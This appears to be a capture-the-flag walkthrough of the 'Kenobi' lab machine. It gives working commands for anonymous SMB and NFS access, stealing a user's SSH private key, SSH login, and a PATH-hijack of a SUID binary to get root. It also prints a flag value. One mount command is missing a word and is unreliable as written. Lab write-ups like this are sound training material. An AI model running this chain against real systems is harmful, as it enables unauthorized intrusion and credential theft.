First of all, we scan the open services with Nmap:

- `21/tcp` ftp
- `22/tcp` ssh
- `80/tcp` http
- `111/tcp` rpcbind
- `139/tcp`, `445/tcp` smb
- `2049/tcp` nfs

I usually like to enumerate port 80 first. I just found a landing page based on the famous movie *Star Wars*—nothing weird there.

Then, I decided to investigate ports 139 and 445. I thought it would be nice to see what shares could be spicy or maybe give us a way into the target system, like an anonymous login:


`smbclient -L //TARGET_IP -N`

And we got it! Anonymous access is allowed. So let's keep grinding and connect to the share:

`smbclient //TARGET_IP/anonymous -N`

If we type `ls`, we notice there is a file called `log.txt`. Let's download it with `get log.txt` so we can read it on our local machine with `cat`.

Once we check `log.txt`, we get two super useful pieces of info: first, the existence of a user called `kenobi`, and second, the path where their `SSH private key` is stored:

`/home/kenobi/.ssh/id_rsa`

At this point, instead of digging deeper into ProFTPD, I remembered that the nfs service was open too. Let's check what we can mount on our local machine:

`showmount -e TARGET_IP` 

The output shows we can mount the `/var` directory on our Kali machine. Let's create a directory under `/mnt` (which is the recommended location for temporary mounts) and mount it there:

`sudo mkdir /mnt/nfskenobi`
`sudo -t nfs TARGET_IP:/var /mnt/nfskenobi`

When I checked the mounted directory, I realized investigating ProFTPD wasn't even necessary because the private key was already sitting right there inside `/mnt/nfskenobi/tmp/`.

So I copied the private key and saved it locally in a file called `kenobikeys`:

`nano kenobikeys`
(Paste the key with `CTRL+SHIFT+V` and save.)

Now remember, `port 22` is also open, and we have both the username and the private key to log in `via SSH`. First, don't forget to give `kenobikeys` read and write permissions only for the owner. SSH will reject the key if the permissions are too open:

`chmod 600 kenobikeys`

Now we are ready to jump into the target server:

`ssh -i kenobikeys kenobi@TARGET_IP`

We're in! Running `ls` shows share and `user.txt`, where our first flag is waiting -> `d0b0f3f53b6caa532a83915e19224899`

That's great, but now comes the main goal: getting `root`. How do we do it?

First, let's search for files with the SUID bit enabled across the system:

`find / -perm -u=s -type f 2>/dev/null`

This helps us spot binaries that run with their owner's privileges, especially anything out of the ordinary

But then `/usr/bin/menu`appeared.

When we run strings `/usr/bin/menu`, we can see it calls `curl -I localhost`, `uname -r`, and `ifconfig` without using their full paths.

That's a classic sign of a `PATH hijacking vulnerability`, so let's manipulate our `$PATH` to spawn a root shell.

Let's write `/bin/bash` into a fake `ifconfig`

Give all the permissions with `chmod 777`

Next, we prepend the current directory (.) to our $PATH so the system looks here first:

`export PATH=.:$PATH`

Finally, we run `/usr/bin/menu` and select `option 3` (`ifconfig`), which executes our fake ifconfig as root and gives us a full root shell!
